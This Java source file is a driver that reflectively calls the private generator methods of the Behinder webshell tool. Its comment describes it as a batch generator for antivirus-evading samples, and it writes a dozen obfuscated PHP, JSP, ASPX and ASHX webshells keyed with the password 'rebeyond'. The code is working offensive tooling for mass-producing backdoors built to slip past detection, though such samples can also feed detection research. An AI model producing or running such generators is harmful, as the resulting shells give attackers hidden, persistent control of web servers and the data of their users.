import java.io.File;
import java.lang.reflect.Method;
import java.nio.charset.Charset;
import java.nio.file.Files;
import net.rebeyond.behinder.ui.controller.FreeShellPaneController;

/**
 * 免杀样本批量生成驱动：反射调用 FreeShellPaneController 各语言 gen 方法，
 * 与 GUI"生成"按钮走同一份代码路径。用法: java -cp "gen-bin;Behinder.jar" GenSamples <输出目录>
 */
public class GenSamples {
    public static void main(String[] args) throws Exception {
        FreeShellPaneController c = new FreeShellPaneController();
        File outDir = new File(args[0]);
        outDir.mkdirs();

        Method php = FreeShellPaneController.class.getDeclaredMethod("genPhp",
                String.class, int.class, int.class, boolean.class, boolean.class);
        php.setAccessible(true);
        write(outDir, "sample1_default_invoke_chr.php", (String)php.invoke(c, "rebeyond", 0, 0, true, true));
        write(outDir, "sample2_invoke_b64.php", (String)php.invoke(c, "rebeyond", 0, 1, true, true));
        write(outDir, "sample3_assert_split_php7.php", (String)php.invoke(c, "rebeyond", 1, 2, true, true));
        write(outDir, "sample4_cf_chr_php74.php", (String)php.invoke(c, "rebeyond", 2, 0, true, true));
        write(outDir, "sample12_php_varfunc.php", (String)php.invoke(c, "rebeyond", 3, 0, true, true));

        Method jsp = FreeShellPaneController.class.getDeclaredMethod("genJsp",
                String.class, int.class, int.class, boolean.class, boolean.class);
        jsp.setAccessible(true);
        write(outDir, "sample5_jsp_default.jsp", (String)jsp.invoke(c, "rebeyond", 0, 0, true, true));
        write(outDir, "sample6_jsp_char_reflect.jsp", (String)jsp.invoke(c, "rebeyond", 2, 1, true, true));
        write(outDir, "sample7_jsp_chain_ab.jsp", (String)jsp.invoke(c, "rebeyond", 1, 0, true, true));

        Method jspRefl = FreeShellPaneController.class.getDeclaredMethod("genJspRefl",
                String.class, int.class, boolean.class, boolean.class);
        jspRefl.setAccessible(true);
        write(outDir, "sample11_jsp_fullreflect.jsp", (String)jspRefl.invoke(c, "rebeyond", 1, true, true));

        Method aspx = FreeShellPaneController.class.getDeclaredMethod("genAspx",
                String.class, int.class, int.class, boolean.class, boolean.class);
        aspx.setAccessible(true);
        write(outDir, "sample8_aspx_default.aspx", (String)aspx.invoke(c, "rebeyond", 0, 0, true, true));
        write(outDir, "sample9_aspx_char_reflect.aspx", (String)aspx.invoke(c, "rebeyond", 2, 1, true, true));

        Method ashx = FreeShellPaneController.class.getDeclaredMethod("genAshx",
                String.class, int.class, int.class, boolean.class, boolean.class);
        ashx.setAccessible(true);
        write(outDir, "sample10_ashx_default.ashx", (String)ashx.invoke(c, "rebeyond", 0, 0, true, true));
    }

    private static void write(File dir, String name, String code) throws Exception {
        Files.write(new File(dir, name).toPath(), code.getBytes(Charset.forName("UTF-8")));
        System.out.println(name + "  <-  " + code.length() + " bytes");
    }
}
